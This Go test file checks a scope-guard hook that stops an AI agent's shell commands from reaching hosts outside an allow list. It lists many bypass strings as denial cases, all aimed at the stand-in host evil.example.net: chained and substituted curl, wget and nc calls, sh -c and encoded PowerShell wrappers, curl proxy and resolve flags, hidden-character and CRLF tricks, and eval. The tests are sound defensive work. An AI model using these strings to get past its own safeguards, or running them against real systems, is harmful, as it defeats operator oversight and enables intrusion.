package agent

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"testing"
	"unicode/utf16"
)

// The out-of-scope host every bypass below smuggles past the old splitter. The
// in-scope host stands for the task's own asset.
const (
	inScope  = "app.example.com"
	outScope = "evil.example.net"
)

var bypassAllow = []string{inScope}

// TestScopeBypassSingleAmpersand: `cmd & cmd` backgrounds the first command and
// runs the second; the old splitter only knew ; && || |.
func TestScopeBypassSingleAmpersand(t *testing.T) {
	cases := []string{
		"curl -s http://app.example.com & curl -s http://evil.example.net",
		"true & nmap -sV evil.example.net",
		"curl app.example.com &nc evil.example.net 4444",
	}
	for _, c := range cases {
		assertDenied(t, c)
	}
	// Redirections are not separators and must stay allowed.
	for _, c := range []string{
		"curl -s -o /dev/null http://app.example.com 2>&1",
		"curl -s http://app.example.com &> /dev/null",
	} {
		assertAllowed(t, c)
	}
}

// TestScopeBypassCommandSubstitution: $(…) and backticks run their body before
// the outer command; the destination lives inside the substitution.
func TestScopeBypassCommandSubstitution(t *testing.T) {
	cases := []string{
		"echo $(curl -s http://evil.example.net/x)",
		"curl -s http://app.example.com/$(nslookup evil.example.net)",
		"echo `nmap -sV evil.example.net`",
		"X=`wget http://evil.example.net/p`; echo $X",
		"echo $(echo $(curl evil.example.net))",
	}
	for _, c := range cases {
		assertDenied(t, c)
	}
	// An unbalanced substitution hides its body: fail closed.
	assertDenied(t, "echo $(curl http://evil.example.net")
	// Plain $(…) around a local command is everyday work.
	assertAllowed(t, "echo $(date) $(pwd)")
	assertAllowed(t, "cd $(mktemp -d) && ls")
}

// TestScopeBypassShellWrapper: sh -c / cmd /c / powershell -Command|-EncodedCommand
// hand the real command to a child shell the top-level scan never parsed.
func TestScopeBypassShellWrapper(t *testing.T) {
	psEnc := encodePSUTF16("Invoke-WebRequest -Uri http://evil.example.net/x")
	cases := []string{
		`sh -c 'curl http://evil.example.net'`,
		`bash -c "nmap -sV evil.example.net"`,
		`/bin/bash -lc 'nc evil.example.net 4444'`,
		`cmd /c "curl http://evil.example.net"`,
		`powershell -Command "Invoke-WebRequest http://evil.example.net"`,
		`pwsh -c "Invoke-RestMethod https://evil.example.net/a"`,
		`powershell -EncodedCommand ` + psEnc,
		`powershell -w hidden -enc ` + psEnc,
		`sh -c 'powershell -Command "iwr evil.example.net"'`,
	}
	for _, c := range cases {
		assertDenied(t, c)
	}
	// A wrapper running local work stays allowed.
	assertAllowed(t, `sh -c 'ls -la'`)
	assertAllowed(t, `bash -c "echo $(date)"`)
	// A wrapper whose script is not inline cannot be analyzed: fail closed.
	assertDenied(t, `sh -c "$CMD"`)
	assertDenied(t, `powershell -Command $payload`)
}

// TestScopeBypassProxyDNSFlags: curl's -x/--proxy/--connect-to/--resolve carry
// a destination as their value; a leading '-' must not hide it.
func TestScopeBypassProxyDNSFlags(t *testing.T) {
	cases := []string{
		"curl -x evil.example.net:8080 http://app.example.com",
		"curl --proxy http://evil.example.net:3128 http://app.example.com",
		"curl --connect-to app.example.com:443:evil.example.net:443 http://app.example.com",
		"curl --resolve app.example.com:443:evil.example.net https://app.example.com",
		"curl --preproxy evil.example.net:8080 http://app.example.com",
		"curl -x=evil.example.net http://app.example.com",
	}
	for _, c := range cases {
		assertDenied(t, c)
	}
	// A proxy to an in-scope host stays allowed; a loopback proxy is reported
	// because it is not in the allow list (fail closed — the operator must add it).
	assertAllowed(t, "curl -x app.example.com:8080 http://app.example.com")
	assertDenied(t, "curl -x 127.0.0.1:8080 http://app.example.com")
	assertAllowed(t, "curl -sS -oN body.txt http://app.example.com")
	assertAllowed(t, "nmap --help")
}

// TestScopeBypassControlCharsAndFullwidth: a NUL splits argv in some shells and
// hides the verb from any regex; fullwidth letters hide it from an ASCII scan.
func TestScopeBypassControlCharsAndFullwidth(t *testing.T) {
	cases := []string{
		"curl a\u0000pp.example.com/x & curl evil.example.net",
		"curl\u0000 http://evil.example.net",
		"ｃｕｒｌ ｈｔｔｐ：／／evil.example.net",
		"cu\u200brl http://evil.example.net",
		"curl http://evil.example.net\r\nrm -rf /tmp/x",
	}
	for _, c := range cases {
		assertDenied(t, c)
	}
	// Fullwidth text around a local command normalizes to harmless ASCII.
	assertAllowed(t, "ｅｃｈｏ ｈｅｌｌｏ")
}

// TestScopeBypassDynamicAndExpansion: constructs whose destination only exists at
// run time (eval, ${!x}, %COMSPEC%, PowerShell script blocks) are unknown, and
// unknown must block rather than pass.
func TestScopeBypassDynamicAndExpansion(t *testing.T) {
	cases := []string{
		"eval $(echo curl evil.example.net)",
		`sh -c "$X"`,
		`curl ${URL:-$(cat /tmp/target)}`,
		`curl http://${!HOSTVAR}`,
		`${!CMD}`,
		`%COMSPEC% /c "curl http://evil.example.net"`,
		`pwsh -Command { irm http://evil.example.net }`,
		`powershell -Command { irm http://evil.example.net }`,
	}
	for _, c := range cases {
		assertDenied(t, c)
	}
	assertAllowed(t, "curl -s http://app.example.com/${PATH_SEGMENT}")
	assertAllowed(t, "echo ${HOME}")
}

// TestScopeBypassLocalCommandsStayAllowed: the hardening must not turn ordinary
// local work into a block — that would stop the agent entirely.
func TestScopeBypassLocalCommandsStayAllowed(t *testing.T) {
	cases := []string{
		"echo hello world",
		"ls -la",
		"ls -la | head -n 20",
		"python3 script.py --input data.json",
		"cat notes.txt | grep admin",
		"mkdir -p out/recon && cd out/recon",
		"echo 'v1.2.3 released'",
		"curl -s http://app.example.com/login",
		"nmap -sV app.example.com",
		"grep -rn 'api_key' /var/log/app.log",
		"awk '{print $1}' hosts.txt | sort -u",
		"printf '%s\\n' a b c",
	}
	for _, c := range cases {
		assertAllowed(t, c)
	}
}

// TestScopeGuardFailsClosedOnEmptyAllow: "no scope data" and "scope lookup
// failed" are the same state; both must block when enforcement is on.
func TestScopeGuardFailsClosedOnEmptyAllow(t *testing.T) {
	in := []byte(`{"command":"curl http://app.example.com"}`)
	for name, allow := range map[string]func() []string{
		"nil-slice":   func() []string { return nil },
		"empty-slice": func() []string { return []string{} },
		"blank-entry": func() []string { return []string{" ", ""} },
	} {
		h := withScopeGuard(nil, allow, nil)
		block, msg, _ := h.PreToolUse(context.Background(), "Bash", in)
		if !block {
			t.Fatalf("%s: empty scope must block, got pass", name)
		}
		if msg == "" {
			t.Fatalf("%s: block must carry a reason", name)
		}
	}
	// A layer with no allow resolver at all is a configuration error: block too.
	h := scopeGuardHooks{inner: nil}
	if block, _, _ := h.PreToolUse(context.Background(), "Bash", in); !block {
		t.Fatal("missing allow resolver must block")
	}
}

// TestScopeGuardEnforceOffPasses: switching enforcement off is an operator
// decision, not an error, and must keep passing everything.
func TestScopeGuardEnforceOffPasses(t *testing.T) {
	off := false
	h := withScopeGuard(nil, func() []string { return nil }, func() bool { return off })
	in := []byte(`{"command":"curl http://evil.example.net"}`)
	if block, _, _ := h.PreToolUse(context.Background(), "Bash", in); block {
		t.Fatal("enforce off must pass even with an empty scope")
	}
	on := true
	h = withScopeGuard(nil, func() []string { return nil }, func() bool { return on })
	if block, _, _ := h.PreToolUse(context.Background(), "Bash", in); !block {
		t.Fatal("enforce on with empty scope must block")
	}
}

// TestScopeGuardLogsEmptyScope: the operator must be able to see that a broken
// scope config is blocking every command.
func TestScopeGuardLogsEmptyScope(t *testing.T) {
	var logged int
	prev := scopeGuardLogf
	scopeGuardLogf = func(format string, args ...any) { logged++ }
	defer func() { scopeGuardLogf = prev }()

	h := withScopeGuard(nil, func() []string { return nil }, nil)
	h.PreToolUse(context.Background(), "Bash", []byte(`{"command":"ls"}`))
	if logged == 0 {
		t.Fatal("empty scope block was not logged")
	}
}

func assertDenied(t *testing.T, cmd string) {
	t.Helper()
	if d := deniedTargets(cmd, bypassAllow); len(d) == 0 {
		t.Errorf("bypass not blocked: %q", cmd)
	}
}

func assertAllowed(t *testing.T, cmd string) {
	t.Helper()
	if d := deniedTargets(cmd, bypassAllow); len(d) != 0 {
		t.Errorf("false positive: %q denied for %v", cmd, d)
	}
}

// encodePSUTF16 builds a -EncodedCommand payload the way PowerShell expects it.
func encodePSUTF16(s string) string {
	u := utf16.Encode([]rune(s))
	raw := make([]byte, len(u)*2)
	for i, r := range u {
		raw[2*i] = byte(r)
		raw[2*i+1] = byte(r >> 8)
	}
	return base64.StdEncoding.EncodeToString(raw)
}

var _ = json.Marshal
